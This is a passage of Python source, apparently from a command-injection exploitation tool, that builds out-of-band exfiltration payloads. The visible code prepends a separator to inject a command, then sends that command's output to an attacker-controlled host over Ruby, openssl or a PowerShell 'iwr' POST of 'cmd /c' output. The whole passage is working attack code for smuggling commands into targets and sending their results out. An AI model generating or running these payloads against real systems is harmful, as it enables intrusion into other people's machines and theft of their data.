      return _ruby_prog(hostname, from_stdin=True, cmd=cmd, chain=chain)
    return grouped + pipe + _ruby_prog(hostname, from_stdin=True)
  if transport == "openssl":
    # Handed the command rather than a pipe: the length header has to be written before the body,
    # so the output is counted first instead of being streamed straight onto the connection.
    return _openssl_cmd(hostname, cmd=cmd, chain=chain)
  if transport == "powershell":
    # The lines are joined into one body, with no pipe of its own for cmd.exe to split on.
    return ("powershell.exe -c iwr -Uri " + _url(hostname) + " -Method POST -Body "
            "((cmd /c '" + cmd + "') -join [Environment]::NewLine) -UseBasicParsing")
  return ""

"""
Out-of-band payload that sends the output of a command to the server.
"""
def exfiltrate(separator, transport, hostname, cmd):
  command = exfil_command(transport, hostname, cmd, separator=separator)
  if not command:
    return ""
  payload = separator + command
  return checks.terminate_oob_payload(payload, separator)

# eof
